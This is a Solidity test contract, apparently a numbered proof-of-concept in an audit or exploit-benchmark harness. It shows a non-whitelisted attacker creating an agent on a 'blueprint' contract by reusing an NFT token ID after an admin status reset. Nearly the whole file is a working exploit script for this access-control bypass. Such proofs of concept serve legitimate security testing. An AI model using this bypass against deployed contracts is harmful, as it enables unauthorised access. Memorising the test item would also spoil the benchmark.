// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L13_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address victim = address(0xB0B);
        address attacker = address(0xBAD);
        uint256 tokenId = 1;

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(victim);
        nft.mint(victim, tokenId);

        bytes32 project1 = keccak256("project-1");
        vm.prank(victim);
        blueprint.createAgentWithWhitelistUsers(
            project1, "proposal-1", address(0), "https://example.com", tokenId
        );

        blueprint.resetAgentCreationStatus(victim, tokenId);
        nft.mint(attacker, tokenId);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker is whitelisted");

        bytes32 project2 = keccak256("project-2");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            project2,
            "proposal-2",
            address(0),
            "https://example.com",
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "agent not created for non-whitelisted attacker"
        );
    }
}
